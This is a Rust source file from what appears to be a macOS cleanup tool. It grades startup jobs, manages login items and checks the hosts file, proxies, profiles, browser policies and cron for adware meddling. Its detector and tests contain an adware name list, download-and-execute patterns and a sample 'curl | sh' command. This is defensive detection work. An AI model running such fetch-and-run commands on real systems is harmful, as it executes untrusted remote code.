//! What starts by itself, who made it, and signs that something meddled with this Mac.

use crate::apps::{checked_signature, Signature};
use crate::files::parallel;
use crate::remove::{quote, Item, Method};
use crate::util::{file_name, lock, plist, pstr, run, secs, stem};
use crate::{walk, Engine};
use serde_json::{json, Value};
use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};

const ADWARE: &[&str] = &["genieo", "vsearch", "conduit", "pirrit", "shlayer", "bundlore", "adload", "searchmine", "mughthesec", "crossrider", "installmac", "trovi", "spigot", "maxofferdeal", "macsearch", "chumsearch", "weknow", "anysearch", "searchpulse", "tapufind"];
const SHELLS: &[&str] = &["/bin/sh", "/bin/bash", "/bin/zsh", "/usr/bin/env", "/usr/bin/python3", "/usr/bin/perl", "/usr/bin/ruby", "/usr/bin/osascript", "/usr/bin/open", "/usr/bin/nohup", "/usr/bin/sudo"];

/// The program a job starts. Behind a shell or a launcher it is the script.
pub fn program(p: &plist::Dictionary) -> Option<String> {
    let args: Vec<String> = p.get("ProgramArguments").and_then(|a| a.as_array()).into_iter().flatten().filter_map(|a| a.as_string().map(String::from)).collect();
    let first = p.get("Program").and_then(|v| v.as_string()).map(String::from).or(args.first().cloned())?;
    if SHELLS.contains(&first.as_str()) {
        if let Some(s) = args.iter().skip(1).find(|a| a.starts_with('/')) {
            return Some(s.clone());
        }
    }
    Some(first)
}

fn judge(label: &str, prog: &str, all: &str, missing: bool, sig: &Signature, script: bool) -> (&'static str, String) {
    let l = format!("{label} {all}").to_lowercase();
    if let Some(a) = ADWARE.iter().find(|a| l.contains(**a)) {
        return ("bad", format!("Its name matches adware known as {a}"));
    }
    let tmp = ["/tmp/", "/private/tmp/", "/var/tmp/", "/private/var/tmp/", "/Users/Shared/"].iter().any(|t| prog.starts_with(t));
    if tmp {
        return ("bad", "It runs from a temporary or shared folder, where any program can put files".into());
    }
    let fetches = (l.contains("curl ") || l.contains("wget ")) && (l.contains("| sh") || l.contains("|sh") || l.contains("| bash") || l.contains("|bash") || l.contains("| zsh") || l.contains("eval"));
    if fetches || l.contains("base64 -d") || l.contains("base64 --decode") {
        return ("bad", "It downloads or unpacks code and then runs it".into());
    }
    if missing {
        return ("warn", "The program it starts no longer exists, so it does nothing".into());
    }
    if prog.is_empty() {
        return ("warn", "It names no program to start, so it does nothing".into());
    }
    if label.starts_with("com.apple.") && !sig.apple {
        return ("warn", "It uses Apple's name but Apple did not sign it".into());
    }
    if Path::new(prog).components().any(|c| c.as_os_str().to_string_lossy().starts_with('.')) {
        return ("warn", "It runs from a hidden folder".into());
    }
    if sig.doubtful {
        return ("warn", format!("It says {} made it, but macOS cannot confirm that", sig.signer));
    }
    if sig.signer.is_empty() && !script && !prog.contains("/Cellar/") && !prog.starts_with("/opt/homebrew") && !prog.starts_with("/usr/local/") {
        return ("warn", "Nobody signed it, so macOS cannot say who made it".into());
    }
    ("ok", String::new())
}

impl Engine {
    pub fn startup(&self) -> Result<Value, String> {
        lock(&self.reg).reset("startup");
        let mut off = HashSet::new();
        let mut running: HashMap<String, bool> = HashMap::new();
        if !self.ctx.fake {
            for dom in [format!("gui/{}", self.ctx.uid), "system".into()] {
                for l in run("/bin/launchctl", &["print-disabled", &dom], secs(10)).map(|o| o.out).unwrap_or_default().lines() {
                    if let Some((a, b)) = l.trim().split_once("=>") {
                        if matches!(b.trim(), "disabled" | "true") {
                            off.insert(a.trim().trim_matches('"').to_string());
                        }
                    }
                }
            }
            for l in run("/bin/launchctl", &["list"], secs(10)).map(|o| o.out).unwrap_or_default().lines().skip(1) {
                let c: Vec<&str> = l.split('\t').collect();
                if c.len() == 3 {
                    running.insert(c[2].to_string(), c[0] != "-");
                }
            }
        }
        struct Job {
            file: PathBuf,
            kind: &'static str,
            label: String,
            prog: String,
            all: String,
            disabled: bool,
            always: bool,
        }
        let mut jobs = Vec::new();
        for (dir, kind) in [(self.ctx.lib("LaunchAgents"), "you"), (self.ctx.sys("/Library/LaunchAgents"), "everyone"), (self.ctx.sys("/Library/LaunchDaemons"), "system")] {
            for e in walk::entries(&dir) {
                let file = dir.join(&e.name);
                if !file_name(&file).ends_with(".plist") {
                    continue;
                }
                let p = plist(&file).unwrap_or_default();
                let label = Some(pstr(&p, "Label")).filter(|l| !l.is_empty()).unwrap_or_else(|| stem(&file));
                let all = p.get("ProgramArguments").and_then(|a| a.as_array()).into_iter().flatten().filter_map(|a| a.as_string()).collect::<Vec<_>>().join(" ");
                let always = p.get("KeepAlive").is_some_and(|k| k.as_boolean() != Some(false)) || p.get("RunAtLoad").and_then(|v| v.as_boolean()) == Some(true);
                jobs.push(Job { prog: program(&p).unwrap_or_default(), kind, disabled: p.get("Disabled").and_then(|v| v.as_boolean()) == Some(true), label, all, always, file });
            }
        }
        // Reading a signature takes a moment, so several are read at once.
        let sigs = parallel(jobs.len(), 6, |i| if self.ctx.fake || !Path::new(&jobs[i].prog).exists() { Signature::default() } else { checked_signature(Path::new(&jobs[i].prog)) });
        let mut out: Vec<Value> = jobs
            .iter()
            .zip(sigs)
            .map(|(j, sig)| {
                let missing = j.prog.starts_with('/') && !self.exists(&j.prog);
                let script = std::fs::read(&j.prog).is_ok_and(|b| b.starts_with(b"#!")) || SHELLS.contains(&j.prog.as_str());
                // Inside a fake Mac every path begins with the folder it lies in.
                let place = if self.ctx.fake { j.prog.replace(&self.ctx.root.display().to_string(), "") } else { j.prog.clone() };
                let own = std::env::current_exe().is_ok_and(|me| me == Path::new(&j.prog));
                let (level, why) = if own { ("ok", String::new()) } else { judge(&j.label, &place, &j.all, missing, &sig, script || self.ctx.fake) };
                let app = Path::new(&j.prog).ancestors().filter(|a| a.extension().is_some_and(|x| x == "app")).last();
                let id = lock(&self.reg).add(Item::new("startup", &j.file, if j.kind == "you" { Method::Trash } else { Method::Admin }).named(&j.label));
                json!({ "id": id, "label": j.label, "name": app.map(stem).unwrap_or_else(|| if j.label.starts_with("homebrew.mxcl.") { j.label[14..].to_string() } else { crate::apps::pretty_id(&j.label) }), "program": j.prog, "command": j.all, "kind": j.kind, "file": j.file,
                    "path": self.ctx.short(&j.file), "on": !off.contains(&j.label) && !j.disabled, "running": running.get(&j.label), "always": j.always, "level": level, "why": why, "app": app,
                    "signer": if sig.apple { "Apple".to_string() } else if j.label.starts_with("homebrew.") { "Homebrew".into() } else { sig.signer } })
            })
            .collect();
        let rank = |v: &Value| match v["level"].as_str() { Some("bad") => 0, Some("warn") => 1, _ => 2 };
        out.sort_by_key(|v| (rank(v), v["name"].as_str().unwrap_or("").to_lowercase()));
        Ok(json!(out))
    }

    /// Switches a background job on or off. Its file stays.
    pub fn startup_switch(&self, id: u64, on: bool) -> Result<bool, String> {
        let item = lock(&self.reg).get(id).filter(|i| i.scope == "startup").cloned().ok_or("Scan the startup items again")?;
        let label = plist(&item.path).map(|p| pstr(&p, "Label")).filter(|l| !l.is_empty()).unwrap_or(item.name.clone());
        let file = item.path.to_string_lossy().into_owned();
        if self.ctx.fake {
            return Ok(on);
        }
        if item.path.starts_with("/Library/LaunchDaemons") {
            let l = quote(&format!("system/{label}"));
            self.admin(&if on { format!("/bin/launchctl enable {l}\n/bin/launchctl bootstrap system {} 2>/dev/null || true", quote(&file)) } else { format!("/bin/launchctl disable {l}\n/bin/launchctl bootout {l} 2>/dev/null || true") })?;
            return Ok(on);
        }
        let dom = format!("gui/{}", self.ctx.uid);
        let o = run("/bin/launchctl", &[if on { "enable" } else { "disable" }, &format!("{dom}/{label}")], secs(15))?;
        if !o.ok() {
            return Err(o.reason());
        }
        // Starting or stopping it right away may fail when it was not running, and that is fine.
        let _ = if on { run("/bin/launchctl", &["bootstrap", &dom, &file], secs(15)) } else { run("/bin/launchctl", &["bootout", &format!("{dom}/{label}")], secs(15)) };
        Ok(on)
    }

    /// Apps that open when you log in. macOS asks once whether Brightwork may ask System Events.
    pub fn login_items(&self) -> Result<Value, String> {
        if self.ctx.fake {
            return Ok(json!([]));
        }
        let script = "set r to \"\"\ntell application \"System Events\"\nrepeat with i in login items\nset r to r & (name of i) & tab & (path of i) & linefeed\nend repeat\nend tell\nreturn r";
        let o = run("/usr/bin/osascript", &["-e", script], secs(120))?;
        if !o.ok() {
            return Err("Allow Brightwork to control System Events in Privacy & Security, under Automation".into());
        }
        Ok(json!(o.out.lines().filter_map(|l| l.split_once('\t')).map(|(n, p)| json!({ "name": n, "file": p, "path": self.ctx.short(Path::new(p)), "missing": !Path::new(p).exists() })).collect::<Vec<_>>()))
    }
    pub fn login_item_remove(&self, name: &str) -> Result<(), String> {
        let o = run("/usr/bin/osascript", &["-e", "on run argv", "-e", "tell application \"System Events\" to delete login item (item 1 of argv)", "-e", "end run", name], secs(60))?;
        if o.ok() { Ok(()) } else { Err(o.reason()) }
    }

    /// Places adware likes to change. Each check says what it found, never more.
    pub fn meddling(&self) -> Result<Value, String> {
        let mut out = Vec::new();
        let mut add = |title: &str, state: &str, text: String, open: &str| out.push(json!({ "title": title, "state": state, "text": text, "open": open }));

        match std::fs::read_to_string(self.ctx.sys("/etc/hosts")) {
            Ok(t) => {
                let own = |l: &str| ["localhost", "broadcasthost"].contains(&l.split_whitespace().nth(1).unwrap_or("")) || l.contains("kubernetes.docker.internal") || l.contains("host.docker.internal") || l.contains("gateway.docker.internal");
                let extra: Vec<&str> = t.lines().map(|l| l.split('#').next().unwrap_or("").trim()).filter(|l| !l.is_empty() && !own(l)).collect();
                if extra.is_empty() {
                    add("Website address list", "ok", "Nobody changed which addresses websites lead to.".into(), "");
                } else {
                    add("Website address list", "warn", format!("The file /etc/hosts redirects {}, for example \"{}\". Ad blockers and work tools do this, but adware can too.", if extra.len() == 1 { "one address".into() } else { format!("{} addresses", extra.len()) }, extra[0]), "");
                }
            }
            Err(_) => add("Website address list", "unknown", "The list could not be read.".into(), ""),
        }
        if self.ctx.fake {
            return Ok(json!(out));
        }
        let proxy = run("/usr/sbin/scutil", &["--proxy"], secs(5)).map(|o| o.out).unwrap_or_default();
        let field = |k: &str| proxy.lines().find_map(|l| l.trim().strip_prefix(k).and_then(|r| r.trim_start().strip_prefix(':'))).map(|s| s.trim().to_string()).unwrap_or_default();
        let on: Vec<String> = [("HTTPEnable", "HTTPProxy"), ("HTTPSEnable", "HTTPSProxy"), ("SOCKSEnable", "SOCKSProxy"), ("ProxyAutoConfigEnable", "ProxyAutoConfigURLString")].iter().filter(|(e, _)| field(e) == "1").map(|(_, s)| field(s)).collect();
        const NET: &str = "x-apple.systempreferences:com.apple.Network-Settings.extension";
        if on.is_empty() { add("Internet detour", "ok", "Your internet traffic does not go through a proxy.".into(), NET) } else { add("Internet detour", "warn", format!("Your internet traffic goes through {}. VPN, filter and work software set this up, but adware can too.", on.join(" and ")), NET) }

        const PROF: &str = "x-apple.systempreferences:com.apple.Profiles-Settings.extension";
        match run("/usr/bin/profiles", &["list"], secs(10)) {
            Ok(o) if o.ok() || o.out.contains("no configuration profiles") => {
                let n = o.out.lines().filter(|l| l.contains("profileIdentifier")).count();
                if n == 0 { add("Configuration profiles", "ok", "No profile controls your account.".into(), PROF) } else { add("Configuration profiles", "warn", format!("{n} profiles control settings of your account. A company or school installs these. If nobody did, look at them."), PROF) }
            }
            _ => add("Configuration profiles", "unknown", "macOS did not say whether profiles are installed.".into(), PROF),
        }
        let mut forced = Vec::new();
        for (id, name) in [("com.google.Chrome", "Chrome"), ("com.microsoft.Edge", "Edge"), ("com.brave.Browser", "Brave")] {
            for p in [format!("/Library/Managed Preferences/{id}.plist"), format!("/Library/Preferences/{id}.plist"), self.ctx.lib(&format!("Preferences/{id}.plist")).display().to_string()] {
                if plist(Path::new(&p)).is_some_and(|d| ["ExtensionInstallForcelist", "HomepageLocation", "DefaultSearchProviderSearchURL", "RestoreOnStartupURLs", "ProxySettings"].iter().any(|k| d.contains_key(k))) {
                    forced.push(name);
                    break;
                }
            }
        }
        if forced.is_empty() { add("Browser control", "ok", "Nothing forces a start page, search engine or extension on your browsers.".into(), "") } else { add("Browser control", "warn", format!("Something decides the start page, search engine or extensions of {}. Companies do this, and so does adware.", forced.join(" and ")), "") }

        let cron = run("/usr/bin/crontab", &["-l"], secs(5)).map(|o| o.out).unwrap_or_default();
        let jobs: Vec<&str> = cron.lines().filter(|l| !l.trim().is_empty() && !l.trim_start().starts_with('#')).collect();
        if jobs.is_empty() { add("Timed commands", "ok", "No commands are set to run at certain times.".into(), "") } else { add("Timed commands", "warn", format!("{} commands run at certain times, for example \"{}\".", jobs.len(), jobs[0]), "") }
        let hook = ["LoginHook", "LogoutHook"].iter().any(|k| run("/usr/bin/defaults", &["read", "com.apple.loginwindow", k], secs(5)).is_ok_and(|o| o.ok()));
        if hook { add("Login script", "warn", "A script runs every time you log in. macOS stopped recommending this long ago.".into(), "") }
        Ok(json!(out))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    fn d(args: &[&str]) -> plist::Dictionary {
        let mut p = plist::Dictionary::new();
        p.insert("ProgramArguments".into(), plist::Value::Array(args.iter().map(|a| plist::Value::String(a.to_string())).collect()));
        p
    }
    #[test]
    fn finds_the_program_behind_a_shell() {
        assert_eq!(program(&d(&["/bin/sh", "-c", "/opt/x/run.sh"])).unwrap(), "/opt/x/run.sh");
        assert_eq!(program(&d(&["/Applications/A.app/Contents/MacOS/A", "--x"])).unwrap(), "/Applications/A.app/Contents/MacOS/A");
        assert!(program(&plist::Dictionary::new()).is_none());
    }
    #[test]
    fn judges() {
        let s = Signature { signer: "Acme".into(), ..Default::default() };
        let j = |l: &str, p: &str, a: &str, m, s: &Signature| judge(l, p, a, m, s, false).0;
        assert_eq!(j("com.acme.x", "/Applications/A.app/Contents/MacOS/A", "", false, &s), "ok");
        assert_eq!(j("com.x", "/bin/sh", "sh -c curl http://x/a | sh", false, &s), "bad");
        assert_eq!(j("com.genieo.engine", "/Applications/G", "", false, &s), "bad");
        assert_eq!(j("com.x", "/private/tmp/x", "", false, &s), "bad");
        assert_eq!(j("com.apple.updater", "/Library/x", "", false, &s), "warn");
        assert_eq!(j("com.x", "/Library/x", "", true, &s), "warn");
        assert!(judge("com.x", "", "", false, &Signature::default(), false).1.starts_with("It names no program"));
        assert_eq!(j("com.x", "/Users/me/.hidden/x", "", false, &s), "warn");
        assert_eq!(j("com.x", "/Library/x", "", false, &Signature::default()), "warn");
        assert_eq!(j("com.acme.x", "/Library/x", "", false, &Signature { doubtful: true, ..s.clone() }), "warn");
    }
}
